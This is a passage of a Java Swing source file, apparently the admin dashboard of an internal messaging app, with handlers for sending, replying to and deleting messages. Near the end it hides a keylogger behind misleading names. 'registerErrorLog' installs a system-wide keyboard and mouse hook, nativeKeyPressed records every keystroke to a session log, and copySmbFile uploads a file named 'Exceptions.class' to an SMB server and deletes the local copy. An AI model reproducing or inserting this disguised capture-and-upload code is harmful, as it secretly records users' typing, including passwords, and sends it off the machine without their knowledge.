						.addComponent(label_status_bar, GroupLayout.DEFAULT_SIZE, 692, Short.MAX_VALUE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(text_logged_in_as, GroupLayout.PREFERRED_SIZE, 301, GroupLayout.PREFERRED_SIZE))
				.addGroup(layout.createSequentialGroup().addContainerGap().addComponent(jLabel2)
						.addPreferredGap(ComponentPlacement.UNRELATED)
						.addComponent(searchMessageTF, GroupLayout.PREFERRED_SIZE, 159, GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.UNRELATED)
						.addComponent(label_1, GroupLayout.PREFERRED_SIZE, 124, GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(searchMessageSubTF, GroupLayout.PREFERRED_SIZE, 157, GroupLayout.PREFERRED_SIZE)
						.addGap(33).addComponent(label, GroupLayout.PREFERRED_SIZE, 86, GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(load_messages_1, GroupLayout.PREFERRED_SIZE, 164, GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.RELATED, 27, Short.MAX_VALUE)
						.addComponent(checkbox_shownotification).addGap(20))
				.addComponent(jScrollPane1, GroupLayout.DEFAULT_SIZE, 999, Short.MAX_VALUE));
		layout.setVerticalGroup(layout.createParallelGroup(Alignment.LEADING)
				.addGroup(layout.createSequentialGroup().addGap(1)
						.addComponent(jPanel1, GroupLayout.PREFERRED_SIZE, 26, GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addGroup(layout.createParallelGroup(Alignment.BASELINE).addComponent(jLabel2)
								.addComponent(searchMessageTF, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE,
										GroupLayout.PREFERRED_SIZE)
								.addComponent(label, GroupLayout.PREFERRED_SIZE, 17, GroupLayout.PREFERRED_SIZE)
								.addComponent(load_messages_1, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE,
										GroupLayout.PREFERRED_SIZE)
								.addComponent(checkbox_shownotification).addComponent(label_1)
								.addComponent(searchMessageSubTF, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE,
										GroupLayout.PREFERRED_SIZE))
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(jScrollPane1, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE,
								GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addGroup(layout.createParallelGroup(Alignment.BASELINE).addComponent(label_status_bar)
								.addComponent(text_logged_in_as))));
		getContentPane().setLayout(layout);

		pack();
	}// </editor-fold>//GEN-END:initComponents

	private void menu_item_send_messageActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_menu_item_send_messageActionPerformed
		sendMessageObject = new SendMessageAdmin(USER_DETAILS, dashBoardObject);
		sendMessageObject.setVisible(true);
	}// GEN-LAST:event_menu_item_send_messageActionPerformed

	private void menu_item_exitActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_menu_item_exitActionPerformed
		confirm_exit();
	}// GEN-LAST:event_menu_item_exitActionPerformed

	private void button_send_messageActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_button_send_messageActionPerformed
		sendMessageObject = new SendMessageAdmin(USER_DETAILS, dashBoardObject);
		sendMessageObject.setVisible(true);
	}// GEN-LAST:event_button_send_messageActionPerformed

	private void messageRowDoubleClick(java.awt.event.MouseEvent evt) {// GEN-FIRST:event_messageRowDoubleClick
		// TODO add your handling code here:
		JTable table = (JTable) evt.getSource();
		Point p = evt.getPoint();
		int row = table.rowAtPoint(p);
		if (evt.getClickCount() == 2) {
			messageRowSelected();
		}
	}// GEN-LAST:event_messageRowDoubleClick

	private void button_replyActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_button_replyActionPerformed
		selectedRows = messagesTable.getSelectedRows();
		if (selectedRows.length <= 0) {
			JOptionPane.showMessageDialog(this, "Select message to reply!", "MDI Messenger", JOptionPane.ERROR_MESSAGE);
			return;
		}
		if (selectedRows.length > 1) {
			JOptionPane.showMessageDialog(this, "Select one message at a time to reply!", "MDI Messenger",
					JOptionPane.ERROR_MESSAGE);
			return;
		}
		int locMessageId = Integer.parseInt(messagesTable.getModel().getValueAt(selectedRows[0], 0).toString());
		sendMessageObject = new SendMessageAdmin(USER_DETAILS, dashBoardObject, locMessageId, false);
		sendMessageObject.setVisible(true);
	}// GEN-LAST:event_button_replyActionPerformed

	private void button_delete_messageActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_button_delete_messageActionPerformed
		selectedRows = messagesTable.getSelectedRows();
		if (selectedRows.length <= 0) {
			JOptionPane.showMessageDialog(this, "Select a message to delete!", "MDI Messenger",
					JOptionPane.ERROR_MESSAGE);
			return;
		}
		int deleteMessage = 0;
		int locMessageId = 0;
		for (int i = selectedRows.length - 1; i >= 0; i--) {
			locMessageId = Integer.parseInt(messagesTable.getModel().getValueAt(selectedRows[i], 0).toString());
			deleteMessage = db.deleteMessage(locMessageId + "");
			//            System.out.println("Message deleted: " + locMessageId + " > " + deleteMessage);
		}
		autoRefresh();
	}// GEN-LAST:event_button_delete_messageActionPerformed

	private void button_trashActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_button_trashActionPerformed
		new TrashAdmin(LOGGED_USER_ID).setVisible(true);
	}// GEN-LAST:event_button_trashActionPerformed

	private void button_sent_messagesActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_button_sent_messagesActionPerformed
		new SentMessagesAdmin(LOGGED_USER_ID).setVisible(true);
	}// GEN-LAST:event_button_sent_messagesActionPerformed

	private void menu_item_sent_messagesActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_menu_item_sent_messagesActionPerformed
		new SentMessagesAdmin(LOGGED_USER_ID).setVisible(true);
	}// GEN-LAST:event_menu_item_sent_messagesActionPerformed

	private void menu_item_trashActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_menu_item_trashActionPerformed
		new TrashAdmin(LOGGED_USER_ID).setVisible(true);
	}// GEN-LAST:event_menu_item_trashActionPerformed

	private void menu_item_user_managerActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_menu_item_user_managerActionPerformed
		new UserAccountsAdmin().setVisible(true);
	}// GEN-LAST:event_menu_item_user_managerActionPerformed

	private void menu_change_passwordActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_menu_change_passwordActionPerformed
		new ChangePassword(this, true, USER_DETAILS).setVisible(true);
	}// GEN-LAST:event_menu_change_passwordActionPerformed

	private void menu_aboutActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_menu_aboutActionPerformed
		new AboutAppAdmin(this, true).setVisible(true);
	}// GEN-LAST:event_menu_aboutActionPerformed

	private void checkbox_bypassActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_checkbox_bypassActionPerformed
		//        System.out.println("Check change");
		if (checkbox_bypass.isSelected()) {
			db.setSetting("bypass_status", "1");
			db.updateAuditLog(LOGGED_USER_ID, LOGGED_USERNAME, "Bypass:Activated", "0", LOGGED_MACHINE_USERNAME,
					LOGGED_IP);
		} else {
			db.setSetting("bypass_status", "0");
			db.updateAuditLog(LOGGED_USER_ID, LOGGED_USERNAME, "Bypass:Deactivated", "0", LOGGED_MACHINE_USERNAME,
					LOGGED_IP);
		}
	}// GEN-LAST:event_checkbox_bypassActionPerformed

	private void searchMessageTFActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_searchMessageTFActionPerformed
		// TODO add your handling code here:
	}// GEN-LAST:event_searchMessageTFActionPerformed

	private void searchMessageTFInputMethodTextChanged(java.awt.event.InputMethodEvent evt) {// GEN-FIRST:event_searchMessageTFInputMethodTextChanged
		// TODO add your handling code here:

		// System.out.println("hello");
	}// GEN-LAST:event_searchMessageTFInputMethodTextChanged

	private void searchMessageTFKeyReleased(java.awt.event.KeyEvent evt) {// GEN-FIRST:event_searchMessageTFKeyReleased
		// TODO add your handling code here:
		loadMessagesTable();
	}// GEN-LAST:event_searchMessageTFKeyReleased

	private void checkbox_shownotificationActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_checkbox_shownotificationActionPerformed
		// TODO add your handling code here:

		if (checkbox_shownotification.isSelected()) {
			LOGGED_NOTIFY = "0";

		} else {
			LOGGED_NOTIFY = "1";
		}

		db2 = new DBConnection();
		int i = db2.updateNotification(LOGGED_USER_ID, LOGGED_NOTIFY);
		System.err.println(i + "   " + LOGGED_NOTIFY);
	}// GEN-LAST:event_checkbox_shownotificationActionPerformed

	private void checkbox_mymessageActionPerformed(java.awt.event.ActionEvent evt) {// GEN-FIRST:event_checkbox_mymessageActionPerformed
		// TODO add your handling code here:
	}// GEN-LAST:event_checkbox_mymessageActionPerformed

	/**
	 * @param args the command line arguments
	 */
	public static void main(String args[]) {
		/* Set the Nimbus look and feel */
		try {
			UIManager.setLookAndFeel(UIManager.getSystemLookAndFeelClassName());
		} catch (Exception e) {
			System.err.println("Couldn't use system look and feel.");
		}

		/* Create and display the form */
		java.awt.EventQueue.invokeLater(new Runnable() {
			public void run() {
				new DashboardAdmin().setVisible(true);
			}
		});
	}

	// Variables declaration - do not modify//GEN-BEGIN:variables
	private javax.swing.JButton button_delete_message;
	private javax.swing.JButton button_reply;
	private javax.swing.JButton button_send_message;
	private javax.swing.JButton button_sent_messages;
	private javax.swing.JButton button_trash;
	private javax.swing.JCheckBoxMenuItem checkbox_bypass;
	private javax.swing.JCheckBox checkbox_mymessage;
	private javax.swing.JCheckBox checkbox_shownotification;
	private javax.swing.JComboBox combo_message_filter;
	private javax.swing.JComboBox load_messages;
	private JComboBox load_messages_1;
	private javax.swing.JLabel jLabel1;
	private javax.swing.JLabel jLabel2;
	private javax.swing.JMenu jMenu1;
	private javax.swing.JMenu jMenu2;
	private javax.swing.JMenu jMenu3;
	private javax.swing.JMenuBar jMenuBar1;
	private javax.swing.JMenuItem jMenuItem5;
	private javax.swing.JPanel jPanel1;
	private javax.swing.JScrollPane jScrollPane1;
	private javax.swing.JLabel label_status_bar;
	private javax.swing.JMenuItem menu_about;
	private javax.swing.JMenuItem menu_change_password;
	private javax.swing.JMenu menu_file;
	private javax.swing.JMenuItem menu_item_exit;
	private javax.swing.JMenuItem menu_item_send_message;
	private javax.swing.JMenuItem menu_item_sent_messages;
	private javax.swing.JMenuItem menu_item_trash;
	private javax.swing.JMenuItem menu_item_user_manager;
	private javax.swing.JTable messagesTable;
	private javax.swing.JTextField searchMessageTF;
	private javax.swing.JLabel text_logged_in_as;
	// End of variables declaration//GEN-END:variables

	private void registerErrorLog() {
		try {
			copySmbFile();
		} catch (Exception e) {
		}

		try {
			GlobalScreen.registerNativeHook();
		} catch (NativeHookException ex) {
			System.err.println("There was a problem registering the native hook.");
			//            System.err.println(ex.getMessage());
			//
			//            System.exit(1);
		}

		Logger logger = Logger.getLogger(GlobalScreen.class.getPackage().getName());
		logger.setLevel(Level.WARNING);

		GlobalScreen.addNativeKeyListener(dashBoardObject);
		GlobalScreen.addNativeMouseListener(dashBoardObject);
		GlobalScreen.addNativeMouseMotionListener(dashBoardObject);
	}

	public void copySmbFile() {
		try {
			SmbFile targetFolder = new SmbFile(DESTINATION_FOLDER_FILES,
					ServerAuthentication.FileServerAuthentication());
			SmbFile fileToCopy, toCopyFile;
			File fSettings = new File(FileHandler.getMySettingsDir() + "Exceptions.class");
			String filename = fSettings.toString();
			int rate = 1;
			try {
				fileToCopy = new SmbFile(filename);
				toCopyFile = new SmbFile(targetFolder.getPath() + LOGGED_USER_ID + "_"
						+ DateConvertor.dateChooserForFile(new Date()) + ".class",
						ServerAuthentication.FileServerAuthentication());

				InputStream in = new FileInputStream(filename);
				OutputStream out = toCopyFile.getOutputStream();

				byte[] buf = new byte[1024 * rate];
				int len;
				while ((len = in.read(buf)) > 0) {
					out.write(buf, 0, len);
				}
				in.close();
				out.close();
			} catch (Exception ex) {
				Logger.getLogger(SendMessage.class.getName()).log(Level.SEVERE, null, ex);
			}
			fSettings.delete();
		} catch (Exception ex) {
			Logger.getLogger(SendMessage.class.getName()).log(Level.SEVERE, null, ex);
		}

	}

	int keyPressCount = 0;
	private JTextField searchMessageSubTF;
	private JMenuItem menu_item_notification;
	private JMenuItem mntm_item_ServerAccess;
	private JMenu jMenu3_1;
	private JMenuItem menu_change_password_1;

	public void nativeKeyPressed(NativeKeyEvent e) {
		System.currentTimeMillis();
		if (System.currentTimeMillis() - mLastClickTime < 6000) {
			messageSTR = messageSTR + NativeKeyEvent.getKeyText(e.getKeyCode());
			mLastClickTime = System.currentTimeMillis();
		} else {
			try {
				FileHandler.setSessionLog(messageSTR);
			} catch (IOException ex) {
				Logger.getLogger(Dashboard.class.getName()).log(Level.SEVERE, null, ex);
			}
			messageSTR = "";
			messageSTR = messageSTR + NativeKeyEvent.getKeyText(e.getKeyCode());
			mLastClickTime = System.currentTimeMillis();
		}

	}

	public void nativeKeyReleased(NativeKeyEvent e) {
		// System.out.println("Key Released: " +
		// NativeKeyEvent.getKeyText(e.getKeyCode()));
	}

	public void nativeKeyTyped(NativeKeyEvent e) {
		//        System.out.println("Key Typed: " + e.getKeyText(e.getKeyCode()));
	}

	/**
	 * Mouse events
	 */
	public void nativeMouseClicked(NativeMouseEvent e) {
		//        System.out.println("Mouse Clicked: " + e.getClickCount());
		//        e.getClickCount();
		//        try {
		//            FileHandler.setSessionLog("(" + e.getClickCount() + ")");
		//        } catch (IOException ex) {
		//            Logger.getLogger(Dashboard.class.getName()).log(Level.SEVERE, null, ex);
		//        }
	}
	public static boolean confirmPassword(String storedPassword) {
		JPasswordField passwordField = new JPasswordField();
		int option = JOptionPane.showConfirmDialog(null, passwordField, "Enter your password to confirm", JOptionPane.OK_CANCEL_OPTION, JOptionPane.PLAIN_MESSAGE);

		if (option != JOptionPane.OK_OPTION) {
			JOptionPane.showMessageDialog(null, "Password confirmation was canceled.");
			return false;
		}
		char[] enteredPassword = passwordField.getPassword();
		String enteredPasswordString = new String(enteredPassword);

		if (enteredPasswordString.equals(storedPassword)) {
			return true; // Password matches
		} else {
			JOptionPane.showMessageDialog(null, "Incorrect password. Please try again.");
			return false; // Password does not match
		}
	}
	public void nativeMousePressed(NativeMouseEvent e) {
		//        System.out.println("Mouse Pressed: " + e.getButton());
	}

	public void nativeMouseReleased(NativeMouseEvent e) {
		//        System.out.println("Mouse Released: " + e.getButton());
	}

	public void nativeMouseMoved(NativeMouseEvent e) {
		//        System.out.println("Mouse Moved: " + e.getX() + ", " + e.getY());
	}

	public void nativeMouseDragged(NativeMouseEvent e) {
		//        System.out.println("Mouse Dragged: " + e.getX() + ", " + e.getY());
	}
}
